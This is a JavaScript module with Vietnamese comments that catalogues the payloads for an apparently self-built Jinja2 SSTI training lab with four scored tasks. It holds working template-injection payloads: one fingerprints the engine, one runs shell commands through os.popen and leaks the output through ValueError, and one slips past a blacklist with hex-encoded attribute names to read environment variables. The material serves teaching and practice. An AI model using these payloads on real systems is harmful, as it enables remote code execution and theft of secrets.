// payloads.js — Catalog payload cho stage Khai thác (browser ESM).
//
// PHẢN CHIẾU tests/payloads.mjs (nguồn tham chiếu dùng cho gate M3). Đây là bản
// runtime cho trình duyệt; giữ payload/marker KHỚP với tests/payloads.mjs.
// Khi sửa một bên, đối chiếu bên còn lại (QA Phase 4 kiểm thủ công).
//
// Mỗi flag được nhận diện bằng một PREFIX riêng (không phải bare "FLAG{") để
// detector không false-positive lên flag khác vô tình xuất hiện trong body.

export const MARKERS = {
    // TypeError Python từ polyglot {{ 7/'0' }} → fingerprint Jinja2/Python vs Twig/PHP.
    engine: /unsupported operand type|'int' and 'str'/i,
    // /app/secret/flag_task2.txt rò rỉ qua ValueError.
    ssti: 'FLAG{SSTI_BASIC',
    // /flag_rce.txt đọc qua os.popen, rò rỉ qua ValueError.
    rce: 'FLAG{RCE_0wn3d',
    // FLAG_TASK4 (env) rò rỉ vượt blacklist /safe-render.
    bypass: 'FLAG{BYPASS_F1lt3r'
};

// Oracle exfil: ép ValueError có thông điệp nhúng dữ liệu attacker.
// [].index(<data>) không bao giờ thấy <data> trong list rỗng → Python ném
// "ValueError: <data> is not in list" — "successful error" kinh điển.
const sstiExfil = (shellCommand) =>
    `{{ [].index(config.__class__.__init__.__globals__['os'].popen(${JSON.stringify(shellCommand)}).read()) }}`;

// Bypass filter: tên thuộc tính mã hex né blacklist chuỗi thô trên /safe-render;
// tên env nhạy cảm đi qua param `key` riêng nên `content` không chứa từ bị cấm.
const bypassEnv =
    '{{ [].index(lipsum|attr("\\x5f\\x5fgl\\x6fbals\\x5f\\x5f")|attr("get")("\\x6fs")|attr("environ")|attr("get")(request.args.key)) }}';

// Catalog preset cho UI. Mỗi mục:
//   key, task ('task1'..'task4'), label, points, endpoint, template (payload gốc),
//   buildPath(payload) → đường dẫn same-origin đã encode, marker, hint.
export const PAYLOADS = [
    {
        key: 'engine',
        task: 'task1',
        label: 'T1 · Fingerprint engine',
        points: 15,
        endpoint: '/render',
        template: "{{ 7/'0' }}",
        buildPath: (p) => `/render?content=${encodeURIComponent(p)}`,
        marker: MARKERS.engine,
        submittable: false,   // T1 không có flag — tự tick khi detector nhận diện engine.
        hint: "Chia số cho chuỗi ép TypeError của Python → lộ engine. So với {{ 7*'7' }} (200) để chắc chắn là Jinja2."
    },
    {
        key: 'ssti',
        task: 'task2',
        label: 'T2 · SSTI đọc file (30đ)',
        points: 30,
        endpoint: '/render',
        template: sstiExfil('cat /app/secret/flag_task2.txt'),
        buildPath: (p) => `/render?content=${encodeURIComponent(p)}`,
        marker: MARKERS.ssti,
        submittable: true,
        hint: 'popen("cat ...").read() lấy nội dung file; [].index() ép nó vào ValueError.'
    },
    {
        key: 'rce',
        task: 'task3',
        label: 'T3 · RCE đọc /flag_rce.txt (30đ)',
        points: 30,
        endpoint: '/render',
        template: sstiExfil('cat /flag_rce.txt'),
        buildPath: (p) => `/render?content=${encodeURIComponent(p)}`,
        marker: MARKERS.rce,
        submittable: true,
        hint: 'Cùng oracle nhưng đọc flag RCE ở root (/flag_rce.txt) → chứng minh thực thi lệnh tùy ý.'
    },
    {
        key: 'bypass',
        task: 'task4',
        label: 'T4 · Bypass blacklist (25đ)',
        points: 25,
        endpoint: '/safe-render',
        template: bypassEnv,
        // key=FLAG_TASK4 nằm NGOÀI phần encode của content (đúng như payloads.mjs).
        buildPath: (p) => `/safe-render?content=${encodeURIComponent(p)}&key=FLAG_TASK4`,
        marker: MARKERS.bypass,
        submittable: true,
        extraParam: 'key=FLAG_TASK4',
        hint: 'Hex-encode tên thuộc tính để né blacklist; đưa "FLAG_TASK4" qua &key= nên content không chứa từ cấm.'
    }
];

// Tra cứu nhanh theo task id.
export const PAYLOAD_BY_TASK = Object.fromEntries(PAYLOADS.map((p) => [p.task, p]));

// Điểm mỗi task (đồng bộ scores trong victim/app.py /check).
export const TASK_POINTS = { task1: 15, task2: 30, task3: 30, task4: 25 };
export const TOTAL_POINTS = Object.values(TASK_POINTS).reduce((a, b) => a + b, 0);
